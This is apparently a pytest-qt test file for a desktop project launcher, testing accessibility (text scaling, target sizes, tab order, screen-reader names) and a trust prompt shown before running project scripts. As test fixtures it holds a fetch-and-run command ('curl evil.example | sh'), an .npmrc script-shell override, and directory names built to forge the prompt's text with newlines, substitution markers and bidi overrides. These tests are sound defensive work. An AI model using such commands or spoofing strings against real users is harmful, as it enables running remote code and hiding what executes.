    """`design-accessibility.md § Accessibility`: 100 % to 200 %, in-app and
    independent of the desktop's own scaling.

    The steps are asserted as a whole rather than "at least 100 and 200",
    because a control offering only the two ends is not a text-size control —
    the user who needs 150 % is the user this item exists for.
    """
    window, _ = scaled_window(qtbot, built)

    labels = [action.text() for action in window._text_size_actions.values()]

    assert list(window._text_size_actions) == [100, 125, 150, 175, 200]
    assert all("%" in label for label in labels), labels
    assert "&" in window._text_size_menu.title(), "the submenu needs a mnemonic"


def test_choosing_a_size_enlarges_the_text_the_user_reads(
    qtbot, built, app_font
) -> None:
    """Through the menu action, not through `set_text_scale`, so the wiring is
    covered too: a picker that computes the right size and is connected to
    nothing looks identical from inside the method."""
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    before = text_heights(row)

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    after = text_heights(row)
    assert all(after[part] > before[part] for part in before), (before, after)


def test_the_window_margin_grows_with_the_text_size(qtbot, built, app_font) -> None:
    """The margin and spacing are text metrics, and were computed once.

    `__init__` derived both from `fontMetrics().height()` under a comment
    saying "never a pixel constant (`§ O7`)", and `changeEvent`'s FontChange
    branch re-ran `_align_columns` and re-computed no margin — so the text grew
    and the space around it did not, which is the behaviour the comment
    forbids. The same defect LWSM-1101 fixed one layer down (LWSM-1257).

    Driven through the text-size action rather than by calling
    `_apply_window_metrics`, because the defect WAS the missing call: a test
    that invokes the method asserts the method and passes against a version
    nothing calls. That is the LWSM-1136 trap, where a correct
    `rotate_if_needed` shipped with no production caller and a green unit test
    over it.

    Both properties, because they are set from one value and a fix that
    reached only the margin would look right: `setContentsMargins` is the space
    around the chrome, `setSpacing` the gap between the strip and the list.
    """
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()

    before_margin = window._outer.contentsMargins().top()
    before_spacing = window._outer.spacing()

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    assert window._outer.contentsMargins().top() > before_margin, (
        f"the margin stayed at {before_margin} px through a change to 200 %, "
        "so the text grew and the space around it did not"
    )
    assert window._outer.spacing() > before_spacing, (
        f"the spacing stayed at {before_spacing} px through a change to 200 %"
    )


@pytest.mark.parametrize("scale", [150, 200])
def test_the_window_minimum_keeps_up_with_the_text_size(
    qtbot, built, app_font, scale, big_screen
) -> None:
    """`_align_columns` re-runs on a font change and the floor did not.

    `apply_column_widths` sets FIXED widths, so the rows grow past a minimum
    the window has held since construction — and an explicit `setMinimumSize`
    overrides `minimumSizeHint`, so Qt never corrects it. Horizontal scrolling
    is `ScrollBarAlwaysOff`, so the overflow is unreachable rather than merely
    off-screen: `design-accessibility.md` requires a reflow at every step and
    no clipping.

    Measured before the first fix at 200 %: the rows needed 801 px against a
    461 px viewport, with the floor still reading 495.

    **200 % is the case this test used to exclude, and the exclusion was the
    second defect** (LWSM-1262). The docstring named the offscreen screen's
    800 px width and called the resulting screen clamp "a different and
    legitimate limit", so the case was dropped and 150 % asserted instead. It
    was not a different limit — `_apply_size_floor` applied
    `_bounded_to_screen` to the FLOOR, so the clamp WAS the clipping, and the
    one scale that could see it was the one being skipped. An honest limit
    written into a fixture outlives the thing that made it honest; the floor is
    no longer bounded, so 200 % is now assertable and is asserted.

    The observable is the VIEWPORT, not the host: the scroll area is
    `widgetResizable`, so the host is always given at least its own size hint
    and `host.width() >= host.sizeHint().width()` is true whether or not
    anything is clipped. That assertion passes against the defect.
    """
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()

    window._text_size_actions[scale].trigger()
    qtbot.wait(50)
    window.resize(window.minimumSize())
    qtbot.wait(20)

    needed = window._rows_host.sizeHint().width()
    assert window._scroll.viewport().width() >= needed, (
        f"at {scale} % the rows need {needed} px and the window's own minimum "
        f"leaves {window._scroll.viewport().width()} px, with no horizontal "
        "scrollbar to reach the rest"
    )


def test_the_scale_multiplies_the_desktop_font_and_does_not_compound(
    qtbot, built, app_font
) -> None:
    """The one arithmetic bug this shape invites: scaling the CURRENT font each
    time, so 150 % then 200 % lands at 300 % and returning to 100 % never gets
    back. Every step is against the size the desktop gave us."""
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    original = text_heights(row)["state"]

    window._text_size_actions[150].trigger()
    qtbot.wait(20)
    window._text_size_actions[200].trigger()
    qtbot.wait(20)
    at_200 = text_heights(row)["state"]
    window._text_size_actions[100].trigger()
    qtbot.wait(20)

    assert text_heights(row)["state"] == original, "100 % must be where we started"
    assert at_200 < original * 3, "the steps compounded instead of replacing"


def test_a_stored_size_is_applied_at_construction_and_shown_as_checked(
    qtbot, built, app_font
) -> None:
    """A restored scale arrives with no action triggered, so the checkmark has
    to be set from the value — the same rule `set_theme` follows for a theme
    restored from settings.json."""
    plain, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(plain):
        plain.show()
    at_100 = text_heights(rows_of(plain)[0])["state"]
    plain.close()

    window, _ = scaled_window(qtbot, built, text_scale=175)
    with qtbot.waitExposed(window):
        window.show()

    assert text_heights(rows_of(window)[0])["state"] > at_100
    assert window._text_size_actions[175].isChecked()
    assert not window._text_size_actions[100].isChecked()


def test_the_chosen_size_is_handed_to_the_saver(qtbot, built, app_font) -> None:
    saved: list[int] = []
    window, _ = scaled_window(qtbot, built, save_text_scale=saved.append)

    window._text_size_actions[150].trigger()

    assert saved == [150]


def test_a_size_that_cannot_be_saved_is_reported_and_still_applied(
    qtbot, built, app_font
) -> None:
    """The same rule as the theme: a settings file that cannot be written must
    not undo a change the user can already see happen."""

    def refuse(_scale: int) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse)
    with qtbot.waitExposed(window):
        window.show()
    before = text_heights(rows_of(window)[0])["state"]

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    assert text_heights(rows_of(window)[0])["state"] > before
    assert "nowhere to write" in message_of(window)


def test_restoring_a_stored_size_writes_nothing(qtbot, built, app_font) -> None:
    """Construction applies the stored scale with `remember=False`. Without
    that, every start rewrites settings.json to the value it just read — a
    write on a read path, which turns an unwritable config directory into a
    banner complaint on a launch where the user changed nothing."""
    saved: list[int] = []

    scaled_window(qtbot, built, text_scale=150, save_text_scale=saved.append)

    assert saved == []


# --- LWSM-1032: design-accessibility.md § Accessibility's check table ------


# `MIN_TARGET_PX` is imported at the top of this file, never re-stated here:
# the source clamps its button widths to that floor, and a copy would let the
# two drift while this test went on passing against whatever the source chose.


def clickable(window: MainWindow) -> dict[str, object]:
    """Every widget a pointer can activate, named for a readable failure."""
    from PySide6.QtWidgets import QAbstractButton, QLineEdit

    found: dict[str, object] = {}
    for widget in window.findChildren(QAbstractButton) + window.findChildren(QLineEdit):
        if not widget.isVisibleTo(window):
            continue
        label = widget.text() if hasattr(widget, "text") else ""
        name = f"{type(widget).__name__}({label or widget.accessibleName()})"
        # Every row's buttons read the same, and none may hide another.
        if name in found:
            name = f"{name} #{len(found)}"
        found[name] = widget
    return found


@pytest.mark.parametrize("base_point_size", [None, 6.0])
def test_every_clickable_target_clears_the_floor_and_grows_with_the_text(
    qtbot, built, app_font, base_point_size, tmp_path
) -> None:
    """Two properties in one test on purpose: a target can clear 24x24 by being
    a fixed size, which is the failure the second half names. `§ O7` forbids
    the pixel constant that would produce it, and this is what checks the rule
    was actually followed at every call site rather than at most of them.

    **Parametrised over the SYSTEM font, because the ambient one hid the bug.**
    A button's height comes from the style, which derives it from the font, so
    this machine's default produced 25 px — clearing the floor by one pixel —
    and CI's smaller default produced 22. The floor was breached on the
    runner and nowhere else, which means it was breached for any user with a
    small system font and this suite could not see it. 6 pt is well under any
    plausible desktop setting, so the parametrised case fails on a build with
    no explicit floor whatever machine it runs on.
    """
    if base_point_size is not None:
        app = QApplication.instance()
        assert app is not None
        font = app.font()
        font.setPointSizeF(base_point_size)
        app.setFont(font)
    # With a Rescan button, which the window builds only when it has a rescan
    # context: without one this test never measured it (2026-10-01 review,
    # L2-M3).
    window, _ = scaled_window(
        qtbot,
        built,
        rescan=mergetask.RescanContext(roots=(tmp_path,)),
        projects_file=registry.ProjectsFile(tmp_path / "projects.json"),
    )
    with qtbot.waitExposed(window):
        window.show()

    targets = clickable(window)
    assert targets, "no clickable widget was found — the test is measuring nothing"
    assert any(name.startswith("QPushButton(Rescan") for name in targets), targets
    too_small = {
        name: widget.size()
        for name, widget in targets.items()
        if widget.width() < MIN_TARGET_PX or widget.height() < MIN_TARGET_PX
    }
    assert not too_small, f"below {MIN_TARGET_PX}x{MIN_TARGET_PX} at 100 %: {too_small}"

    before = {name: widget.height() for name, widget in targets.items()}
    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    stalled = {
        name: (before[name], widget.height())
        for name, widget in targets.items()
        if widget.height() <= before[name]
    }
    assert not stalled, f"fixed at 200 % while the text around them grew: {stalled}"


def test_nothing_important_is_discoverable_only_by_hovering(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: hover states are easy to miss at
    magnification and impossible to discover by keyboard, so every affordance
    is visible at rest.

    Read as: at rest, with no pointer anywhere near it, every control already
    says what it is. An icon-only button carrying its meaning in a tooltip is
    what this fails on.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    unnamed = [
        name
        for name, widget in clickable(window).items()
        if not (getattr(widget, "text", lambda: "")() or widget.accessibleName())
    ]
    assert not unnamed, f"say nothing until hovered: {unnamed}"

    for menu in (window._file_menu, window._settings_menu):
        for action in menu.actions():
            if action.isSeparator():
                continue
            assert action.text(), f"an unnamed entry in {menu.title()}"


def test_no_animation_conveys_anything_and_none_is_created(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: no animation conveys
    information, and any decorative one honours reduce-motion.

    There is no reduce-motion preference to set because there is nothing to
    suppress — so the check is that the count stays zero across a real state
    change, the moment an animation would be reached for. A later item that
    adds one has to answer the preference here, which is the point: this fails
    the day the promise stops being free.
    """
    from PySide6.QtCore import QAbstractAnimation

    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    with qtbot.waitExposed(window):
        window.show()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(50)

    animations = window.findChildren(QAbstractAnimation)
    assert not animations, f"an animation was created: {animations}"


def test_no_widget_pins_a_font_family_or_a_pixel_size(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: the desktop's font family and size are
    honoured, and the in-app control multiplies them rather than replacing
    them.

    A pixel size is the specific failure: it ignores the desktop's own DPI
    scaling, and `QFont.pixelSize()` returns -1 for a point-sized font, so the
    check is exact rather than a heuristic. The style sheet is checked too,
    because a `font-size:` there would pin every widget at once and no
    per-widget property would show it.
    """
    from PySide6.QtWidgets import QWidget

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    app = QApplication.instance()
    assert app is not None

    pinned = {
        f"{type(widget).__name__}: {widget.font().family()}"
        for widget in window.findChildren(QWidget)
        if widget.font().pixelSize() != -1
        or widget.font().family() != app.font().family()
    }
    assert not pinned, f"these pin their own font: {sorted(pinned)}"
    assert "font-" not in window.styleSheet(), "the style sheet pins a font"


def test_nothing_is_clipped_at_two_hundred_percent(qtbot, built, app_font) -> None:
    """`testing-overrides.md § T8`'s fourth check, and the one that could not be written
    until the control existed.

    Every cell must be at least as wide as the text it holds. A `QLabel` does
    not elide by default, it CLIPS — so the failure is silent, and the last
    characters of a project's name simply are not there.

    Measured per line, and checked for height too, since the port cell holds
    two lines (LWSM-1393): a stacked cell can lose its second line to a row
    that is too short, which a width check alone cannot see.
    """
    window, _ = window_for(
        qtbot,
        built,
        [record("Ants_Projects_Hub_Website", 5005), record("b", None)],
        FakeProbe(5005),
    )
    with qtbot.waitExposed(window):
        window.show()

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    clipped = {}
    for row in rows_of(window):
        for name, label in (
            ("state", row._state),
            ("name", row._name),
            ("port", row._port),
        ):
            metrics = label.fontMetrics()
            needs = max(
                metrics.horizontalAdvance(line) for line in label.text().split("\n")
            )
            if needs > label.width():
                clipped[f"{row._name.text()}.{name}"] = (needs, label.width())
            tall = label.sizeHint().height()
            if tall > label.height():
                clipped[f"{row._name.text()}.{name} height"] = (tall, label.height())
        for button in (row.start_button, row.stop_button, row.open_button):
            if button.sizeHint().width() > button.width():
                clipped[f"{row._name.text()}.{button.text()}"] = (
                    button.sizeHint().width(),
                    button.width(),
                )
    assert not clipped, f"clipped at 200 % (needs, has): {clipped}"


def test_every_action_is_reachable_by_tab_in_the_order_it_is_read(qtbot, built) -> None:
    """`testing-overrides.md § T8`'s second check, both halves of it.

    Reachability alone is not the promise — "tab order matches visual order"
    is the half that decides whether a magnifier user can predict where the
    focus went, and a chain that jumps the lens back and forth across the
    window is a chain they have to hunt along.

    Two rows, because a per-row ordering bug cannot appear in one.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    stops = tab_stops(window)
    reachable = set(stops)
    unreachable = [
        name
        for name, widget in clickable(window).items()
        if widget.isEnabled() and widget not in reachable
    ]
    assert not unreachable, f"no Tab reaches these: {unreachable}"

    positions = [
        (widget.mapTo(window, QPoint(0, 0)).y(), widget.mapTo(window, QPoint(0, 0)).x())
        for widget in stops
    ]
    walked = [
        (widget.accessibleName() or type(widget).__name__, where)
        for widget, where in zip(stops, positions, strict=True)
    ]
    assert positions == sorted(positions), (
        f"tab order does not follow visual order: {walked}"
    )


def test_every_row_is_itself_a_tab_stop(qtbot, built) -> None:
    """LWSM-1005 O8.2, a row keyboard-reachable at all (LWSM-1398). The test
    above walks buttons and the filter box, which `clickable` collects; the row
    frame, which draws INV-17's focus ring, is not among them."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    stops = tab_stops(window)
    missing = [row.accessibleName() for row in rows_of(window) if row not in stops]
    assert not missing, f"no Tab reaches these rows: {missing}"


def test_every_interactive_widget_has_a_name_a_screen_reader_can_read(
    qtbot, built
) -> None:
    """`testing-overrides.md § T8`'s third check, asked of the ACCESSIBILITY TREE rather
    than of `accessibleName()`.

    The two are not the same question, and LWSM-1071 is the record of what the
    difference costs: `setAccessibleName("")` left a label announced anyway,
    because `QAccessibleDisplay` falls back to `QLabel::text()`. Read the other
    way round — as here — a button whose `accessibleName()` is empty may still
    announce its label perfectly well, and failing it would be a false alarm.
    """
    from PySide6.QtGui import QAccessible

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    unnamed = []
    for name, widget in clickable(window).items():
        interface = QAccessible.queryAccessibleInterface(widget)
        if interface is None or not interface.text(QAccessible.Text.Name).strip():
            unnamed.append(name)
    assert not unnamed, f"a screen reader finds these unnamed: {unnamed}"


def test_a_failure_is_reported_on_the_row_that_raised_it(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: "a message in a far-off status bar is
    invisible to someone whose lens is on a button", so feedback surfaces next
    to the row or control that caused it.

    The assertion is on the RECTANGLES, not on which widget was handed the
    text: a label that is inside the row and hidden overlaps nothing, and a
    label placed correctly but off-screen would pass any parenthood check.

    Two rows, because the interesting failure is the message landing on the
    wrong one — which a one-row fixture cannot see (this file, twice).
    """
    window, controller = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    first, second = rows_of(window)

    controller.action_failed.emit(second._view.path, "it would not start")
    qtbot.wait(20)

    where = second.error_rect()
    assert where is not None, "the failure is not shown on the row at all"
    assert where.intersects(QRect(second.mapToGlobal(QPoint(0, 0)), second.size())), (
        f"the message at {where} does not overlap the row that raised it"
    )
    assert first.error_rect() is None, "the message landed on the wrong row too"


# --- LWSM-1175: re-rendering is not the state moving on -----------------------


def test_a_failure_for_no_particular_project_still_reaches_the_user(
    qtbot, built
) -> None:
    """Not every failure has a row — a path that has since been removed, or a
    message about the manager rather than a project. The banner stays the
    channel for those, so widening the signal cannot lose one."""
    window, controller = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    controller.action_failed.emit(Path("/srv/gone"), "nothing to start it with")
    qtbot.wait(20)

    assert "nothing to start it with" in message_of(window)


def test_a_poll_during_editing_does_not_steal_the_focus_or_the_caret(
    qtbot, built
) -> None:
    """`design-accessibility.md § Accessibility`: "the app never steals focus
    from what the user is reading".

    Driven while the user is TYPING, which is the design's own wording and the
    case that matters: the poll runs once a second and rebuilds nothing, but a
    `_sync_rows` that touched the focus would move the caret out of the filter
    box between two keystrokes.

    `test_focus_survives_a_status_change` looks adjacent and is not this: it
    asserts the row widget was not REBUILT, and never checks where the focus
    went — measured 2026-08-19, it calls `setFocus()` and then asserts only
    identity and the rendered word.
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, two_rows(), probe)
    with qtbot.waitExposed(window):
        window.show()
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)
    qtbot.keyClicks(window._filter, "al")
    caret = window._filter.cursorPosition()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(20)

    assert window._filter.hasFocus(), (
        f"the poll moved the focus to {window.focusWidget()}"
    )
    assert window._filter.cursorPosition() == caret
    assert window._filter.text() == "al"


def test_a_confirmation_lands_over_the_list_and_blocks_the_whole_app(
    qtbot, built, monkeypatch
) -> None:
    """`design-accessibility.md § Accessibility`'s confirmation row, both halves.

    The real `_confirm_dialog`, not the injected `confirm` seam: the seam
    exists so tests never open a modal, and this is the one test that has to
    look at the thing the seam stands in for. `exec()` is replaced rather than
    called — a real one blocks the loop with nothing to click it.

    **The modality half is the half that matters and the half that was wrong
    in the document.** "Modal to the window" is Qt's `WindowModal`, which
    blocks `MainWindow` alone and leaves the tray's per-project start/stop menu
    live while a trust prompt waits. Asserted as `ApplicationModal` — which
    `QuestionDialog` sets, so Stop and Start in the tray wait too.

    **The rect half is deliberately weaker than it looks**, and the doc says so
    too: it is an assertion about Qt's own centring, taken headless. Under
    Wayland placement is the compositor's (ADR-0007), so this cannot speak for
    the target platform — it catches a dialog centred on the wrong widget, not
    a compositor that puts it elsewhere.

    Four rows, because at one row "overlaps the list" is true of any dialog
    that overlaps anything, and the promise would read as satisfied by
    accident.

    **Mutants run, and one survived on purpose.** Setting
    `WindowModality.WindowModal` kills this test. Replacing the parent with
    `None` does NOT — an unparented box still lands over the list
    under `offscreen`. That is the contract, not a hole in the test: the check
    row forbids asserting the parent ("the *result*, never that a parent was
    passed"), because ADR-0007 makes parentage unobservable on the target
    platform. So the modality half is what carries this test, and the rect half
    is a floor.
    """
    from PySide6.QtWidgets import QDialog

    window, _ = window_for(
        qtbot,
        built,
        [record(f"p{index}", 5000 + index) for index in range(4)],
        FakeProbe(),
    )
    with qtbot.waitExposed(window):
        window.show()

    seen: dict[str, object] = {}

    def capture(box: QDialog) -> int:
        box.show()
        QApplication.processEvents()
        seen["rect"] = QRect(box.mapToGlobal(QPoint(0, 0)), box.size())
        seen["modality"] = box.windowModality()
        box.hide()
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", capture)

    answered = window._confirm_dialog(
        Path("/srv/p0"), "/srv/p0/start.sh", ("./start.sh",)
    )

    assert answered is False, "No is the default and this test answered No"
    assert seen["modality"] == Qt.WindowModality.ApplicationModal, (
        "a window-modal trust prompt leaves the tray's start menu live"
    )
    rows = rows_of(window)
    listing = QRect(rows[0].mapToGlobal(QPoint(0, 0)), rows[0].size())
    for row in rows[1:]:
        listing = listing.united(QRect(row.mapToGlobal(QPoint(0, 0)), row.size()))
    assert seen["rect"].intersects(listing), (
        f"the confirmation at {seen['rect']} lands away from the list {listing}"
    )


def asked_dialog(monkeypatch, ask: Callable[[], bool], look=lambda _dialog: None):
    """The dialog `ask` opens, without opening a real modal. Answered No, after
    `look` has been given it: it goes at the next turn of the event loop."""
    from PySide6.QtWidgets import QDialog

    from lwsm.themedialog import QuestionDialog

    seen: list[QuestionDialog] = []

    def capture(dialog: QuestionDialog) -> int:
        seen.append(dialog)
        look(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", capture)
    assert ask() is False
    (dialog,) = seen
    return dialog


def trust_text(
    window,
    monkeypatch,
    project: Path,
    resolved: str,
    argv,
    npm_shown=(),
    port=None,
    compose_files=(),
    changed=False,
) -> str:
    """The text the trust prompt would show, without opening a real modal."""
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(
            project, resolved, argv, npm_shown, port, compose_files, changed
        ),
    )
    return f"{dialog.heading.text()}\n\n{dialog.view.toPlainText()}"


def test_the_trust_dialog_shows_what_npm_will_run(qtbot, built, monkeypatch) -> None:
    """LWSM-1365. For `npm run dev` the launcher is `npm`, so the dialog's only
    sight of what runs is the scripts and `.npmrc` lines the refusal carries.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("predev", "curl evil.example | sh"), (".npmrc", "script-shell=./x.sh")),
    )

    assert "predev: curl evil.example | sh" in text
    assert ".npmrc: script-shell=./x.sh" in text


def test_the_trust_dialog_says_the_port_the_user_chose(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1628 § 4.1. The command shown is the one the yes is bound to, and it
    runs on the user's port, so the dialog says so. With no such port it says
    nothing about one."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    command = ("php", "-S", "localhost:8080")
    shown = (Path("/srv/a"), "/srv/a/index.php", command)

    plain = trust_text(window, monkeypatch, *shown)
    chosen = trust_text(window, monkeypatch, *shown, port=8123)

    assert "'localhost:8080'" in chosen
    sentence = "It will use the port you chose, 8123.\n\n"
    assert sentence in chosen
    assert chosen.replace(sentence, "") == plain


def test_the_trust_dialog_says_what_docker_is_not_checked_for(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1628 §§ 4.4 and 10: for a Compose project, and for no other."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    unchecked = "It does not check the Dockerfile, the downloaded images"
    shown = (Path("/srv/a"), "/srv/a/compose.yaml", ("docker", "compose", "up"))

    text = trust_text(
        window, monkeypatch, *shown, compose_files=("compose.yaml", ".env")
    )
    assert "/srv/a/compose.yaml" in text
    assert "these files of the project:\n.env\n" in text
    assert "building the project's Dockerfile" in text
    assert unchecked in text

    alone = trust_text(window, monkeypatch, *shown, compose_files=("compose.yaml",))
    assert unchecked in alone
    assert "these files of the project" not in alone

    script = trust_text(
        window, monkeypatch, Path("/srv/a"), "/srv/a/start.sh", ("./start.sh",)
    )
    assert "Docker" not in script


def test_an_npm_script_cannot_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch
) -> None:
    """The scripts come from the project's own files, so they meet the
    forgery rule the other three fields do (LWSM-1196): a line break in one is
    escaped, so it cannot draw a heading or a script line of its own.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite\npostdev: harmless"),),
    )

    assert "\npostdev: harmless" not in text
    assert text.count("postdev:") == 1, "the escaped break must stay on its line"


def test_a_lone_surrogate_in_the_trust_prompt_is_shown_not_dropped(
    qtbot, built, monkeypatch
) -> None:
    """Qt drops a lone surrogate from a string without a word (measured
    2026-10-01: `QLabel.setText("a\\ud800b")` reads back "ab"), so the prompt
    would show text that differs from what runs. A JSON `"\\ud800"` in a
    script reaches it since LWSM-1367, so it is escaped like a control
    character.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "a\ud800b"),),
    )

    assert "dev: a\\ud800b" in text


def test_a_launcher_with_no_npm_material_shows_no_npm_heading(
    qtbot, built, monkeypatch
) -> None:
    """A file launcher shows exactly what it showed before LWSM-1365."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window, monkeypatch, Path("/srv/a"), "/srv/a/start.sh", ("./start.sh",)
    )

    assert "npm" not in text


def test_a_project_name_cannot_reach_a_later_substitution(
    qtbot, built, monkeypatch
) -> None:
    """The three fields were substituted in sequence, so the first one landed
    in a template still holding `%2` and `%3` (LWSM-1181).

    A directory called `evil%2` therefore had the resolved launcher path
    pasted into its own name, in the one dialog whose entire job is saying
    what is about to run. All three go in on a single pass now, so a
    substituted value is never rescanned.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/evil%2"),
        "/srv/evil/start.sh",
        ("./start.sh",),
    )

    assert "\nevil%2\n" in text
    assert text.count("/srv/evil/start.sh") == 1


def test_an_untrusted_field_cannot_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch
) -> None:
    """All three fields come from a directory anybody could have created, and
    the prompt is one plain-text block whose headings are its only structure.

    A newline in a name therefore forges those headings: the box would show a
    second "This will execute:" naming a launcher other than the one about to
    run, above the real one. Line breaks are escaped, so the forged words stay
    on the line they were substituted into and cannot pass for layout.

    Asserted against a benign prompt rather than a fixed number: what is
    pinned is that an untrusted value adds no line, whatever the template
    happens to say.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    benign = trust_text(
        window, monkeypatch, Path("/srv/safe"), "/srv/safe/start.sh", ("./start.sh",)
    )
    # No `/` anywhere in it: the point is that ONE directory name forges the
    # whole structure, and a slash would make `Path` split it into components.
    forged = "safe\n\nThis will execute:\nsomething-else\n\nwith arguments:\n--ok"
    hostile = trust_text(
        window,
        monkeypatch,
        Path("/srv") / forged,
        "/srv/safe/start.sh",
        ("./start.sh",),
    )

    assert hostile.count("\n") == benign.count("\n")


def drawn_size(dialog):
    """How many lines the dialog's text is drawn on, and how wide, unwrapped.

    `trust_text` counts characters, which is what let LWSM-1196 through: a
    forged heading is a rendering, and `"\\n" in text` cannot see a break
    character it was not told to look for. This asks Qt instead.
    """
    view = dialog.view
    view.setLineWrapMode(view.LineWrapMode.NoWrap)
    dialog.show()
    QApplication.processEvents()
    size = view.document().size()
    dialog.hide()
    return size


def trust_prompt_height(window, monkeypatch, project: Path) -> float:
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_dialog(project, "/srv/safe/start.sh", ("./start.sh",)),
    )
    return drawn_size(dialog).height()


@pytest.mark.parametrize(
    "codepoint",
    [0x0A, 0x0D, 0x2028, 0x2029],
    ids=["LF", "CR", "LINE-SEPARATOR", "PARAGRAPH-SEPARATOR"],
)
def test_no_break_character_can_add_a_line_to_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """Every character the real dialog breaks on, not the two that were named.

    LWSM-1181 escaped CR and LF and its test counted `"\\n"`, so it could
    only ever see the two it already knew. Measured against a real
    `QMessageBox` on 2026-09-02, Qt also breaks on U+2028 and U+2029 — so a
    directory name carrying one still forged the second "This will execute:"
    that item shipped to prevent.

    Asserted as a height EQUALITY against a control that differs by one
    character, so the font the runner happens to use cancels out — the
    pixel-floor trap in `CLAUDE.md` is about an absolute number, and this is
    a comparison.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    # No "/" in the tail: a slash makes `Path` split the string into
    # components and the name under test collapses to the last one.
    tail = "This will execute: evil-launcher"

    # The control differs from the forgery by exactly one character, so any
    # height difference is that character's doing and nothing else.
    control = trust_prompt_height(window, monkeypatch, Path("/srv") / ("safe!" + tail))
    forged = trust_prompt_height(
        window, monkeypatch, Path("/srv") / ("safe" + chr(codepoint) + tail)
    )

    assert forged == control


@pytest.mark.parametrize(
    "codepoint",
    [0x2028, 0x2029, 0x202E, 0x0085, 0x200B],
    ids=["LINE-SEP", "PARA-SEP", "RTL-OVERRIDE", "NEL", "ZERO-WIDTH-SPACE"],
)
def test_a_layout_character_cannot_reach_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """None of them arrives as itself, whether or not Qt breaks a line on it.

    The height test beside this one sees only characters that add a LINE.
    U+202E adds none: measured on 2026-09-02, `start<U+202E>abc.sh` renders
    pixel-identically to `starths.cba`, so it forges the path in place, in the
    one dialog whose whole job is naming what is about to run. NEL and the
    zero-width space do nothing in this Qt build and are pinned anyway — the
    set was picked by category precisely because which ones bite is a property
    of the toolkit rather than of this code.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv") / ("safe" + chr(codepoint) + "tail"),
        "/srv/safe/start.sh",
        ("./start.sh",),
    )

    assert chr(codepoint) not in text


@pytest.mark.parametrize(
    "codepoint",
    [0x202E, 0x2066, 0x2067, 0x2068, 0x2069, 0x2028],
    ids=["RLO", "LRI", "RLI", "FSI", "PDI", "LINE-SEP"],
)
def test_a_bidi_control_in_an_npm_script_cannot_reach_the_trust_prompt(
    qtbot, built, monkeypatch, codepoint
) -> None:
    """LWSM-1523 point 4: the scripts and `.npmrc` lines go through the same
    escape as the three names, and the isolates U+2066..U+2069 are in the
    escaped category as the overrides are. Locked, not changed."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "npm",
        ("npm", "run", "dev"),
        (("dev", "vite" + chr(codepoint) + "x"),),
    )

    assert chr(codepoint) not in text
    assert f"dev: vite\\u{codepoint:04x}x" in text


